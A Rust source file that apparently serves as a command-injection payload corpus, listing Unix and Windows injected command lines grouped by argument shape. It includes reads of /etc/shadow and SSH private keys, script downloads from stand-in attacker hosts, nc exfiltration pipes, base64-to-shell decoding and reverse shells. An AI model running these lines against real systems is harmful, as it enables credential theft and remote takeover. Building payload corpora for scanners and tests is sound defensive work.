//! The command lines injected, by the shape of their arguments: what an attacker runs to
//! see the system (`id`, `uname -a`), read a file, fetch a script, wait (blind
//! injection), write a file, run code or open a shell, on Unix and on Windows.

/// The shape of a command line's arguments.
#[derive(Clone, Copy, Debug, PartialEq, Eq, PartialOrd, Ord)]
pub(crate) enum Shape {
    /// a probe alone: `id`, `whoami`
    Bare,
    /// flags: `uname -a`, `ipconfig /all`
    Flag,
    /// a path: `cat /etc/passwd`
    Path,
    /// a URL fetched: `wget http://…`
    Url,
    /// a number: `sleep 5`, `ping -c 10 127.0.0.1`
    Number,
    /// a variable: `echo $PATH`
    Variable,
    /// a redirection: `id>/tmp/x`, `2>&1`
    Redirect,
    /// a quoted argument: `sh -c 'id'`, `python -c '…'`
    Quoted,
    /// a pipeline of commands: `cat /etc/passwd|base64`
    Pipeline,
    /// a reverse or bind shell: `nc -e /bin/sh …`, `bash -i >& /dev/tcp/…`
    Shell,
    /// a Windows tool and its own arguments: `net user`, `type c:\…`
    Windows,
}

/// One command line: its shape, its text, and whether it is a Windows one.
#[derive(Clone, Copy, Debug)]
pub(crate) struct Line {
    pub(crate) shape: Shape,
    pub(crate) text: &'static str,
    pub(crate) windows: bool,
}

const fn u(shape: Shape, text: &'static str) -> Line {
    Line {
        shape,
        text,
        windows: false,
    }
}

const fn w(shape: Shape, text: &'static str) -> Line {
    Line {
        shape,
        text,
        windows: true,
    }
}

use Shape::*;

pub(crate) const LINES: &[Line] = &[
    u(Bare, "id"),
    u(Bare, "whoami"),
    u(Bare, "uname"),
    u(Bare, "pwd"),
    u(Bare, "hostname"),
    u(Bare, "ifconfig"),
    u(Bare, "ls"),
    u(Bare, "netstat"),
    u(Bare, "printenv"),
    w(Bare, "whoami"),
    w(Bare, "ipconfig"),
    w(Bare, "systeminfo"),
    w(Bare, "tasklist"),
    w(Bare, "dir"),
    u(Flag, "uname -a"),
    u(Flag, "ls -la"),
    u(Flag, "id -u"),
    u(Flag, "netstat -an"),
    u(Flag, "ps -ef"),
    u(Flag, "ps aux"),
    u(Flag, "ls -lah"),
    u(Flag, "cat -n index.php"),
    w(Flag, "ipconfig /all"),
    w(Flag, "whoami /priv"),
    w(Flag, "netstat -ano"),
    u(Path, "cat /etc/passwd"),
    u(Path, "cat /etc/shadow"),
    u(Path, "ls /"),
    u(Path, "ls -la /var/www"),
    u(Path, "head /etc/hosts"),
    u(Path, "tail /var/log/auth.log"),
    u(Path, "cat ~/.ssh/id_rsa"),
    u(Path, "find / -perm -4000"),
    u(Path, "more /etc/passwd"),
    u(Path, "less /etc/issue"),
    u(Url, "wget http://198.51.100.7/x.sh"),
    u(Url, "curl http://198.51.100.7/x"),
    u(Url, "curl -s http://evil.example/a.sh"),
    u(Url, "wget -q -O- http://evil.example/a"),
    u(Url, "curl https://evil.example/?d=1"),
    u(Url, "lynx -dump http://evil.example/"),
    w(Url, "certutil -urlcache -f http://198.51.100.7/x.exe x.exe"),
    w(
        Url,
        "bitsadmin /transfer j http://198.51.100.7/x.exe c:\\x.exe",
    ),
    u(Number, "sleep 5"),
    u(Number, "sleep 10"),
    u(Number, "sleep 5s"),
    u(Number, "ping -c 10 127.0.0.1"),
    u(Number, "ping -i 30 127.0.0.1"),
    w(Number, "ping -n 10 127.0.0.1"),
    w(Number, "timeout /t 5"),
    u(Variable, "echo $PATH"),
    u(Variable, "echo ${HOME}"),
    u(Variable, "ls $HOME"),
    u(Variable, "cd $HOME"),
    u(Variable, "env $X"),
    u(Redirect, "id>/tmp/x"),
    u(Redirect, "id > /tmp/x"),
    u(Redirect, "uname -a >> /tmp/out"),
    u(Redirect, "ls 2>&1"),
    u(Redirect, "echo x > /var/www/x.php"),
    u(Redirect, "cat </etc/passwd"),
    u(Quoted, "sh -c 'id'"),
    u(Quoted, "bash -c \"id\""),
    u(Quoted, "python -c 'import os;os.system(\"id\")'"),
    u(Quoted, "perl -e 'print 1'"),
    u(Quoted, "php -r 'system(\"id\");'"),
    u(Quoted, "ruby -e 'puts 1'"),
    u(Quoted, "echo 'injected'"),
    u(Pipeline, "cat /etc/passwd|base64"),
    u(Pipeline, "id|nc 198.51.100.7 4444"),
    u(Pipeline, "echo aWQ=|base64 -d|sh"),
    u(Pipeline, "ls|tee /tmp/x"),
    u(Shell, "nc -e /bin/sh 198.51.100.7 4444"),
    u(Shell, "nc 198.51.100.7 4444 -e /bin/bash"),
    u(Shell, "bash -i >& /dev/tcp/198.51.100.7/4444 0>&1"),
    u(Shell, "sh -i"),
    u(Shell, "/bin/sh"),
    u(Shell, "telnet 198.51.100.7 4444"),
    u(Shell, "mkfifo /tmp/f"),
    w(Windows, "net user"),
    w(Windows, "net localgroup administrators"),
    w(Windows, "type c:\\windows\\win.ini"),
    w(Windows, "dir c:\\"),
    w(Windows, "powershell -c whoami"),
    w(Windows, "cmd /c whoami"),
    w(Windows, "reg query hklm\\software"),
    w(Windows, "type %systemroot%\\win.ini"),
];
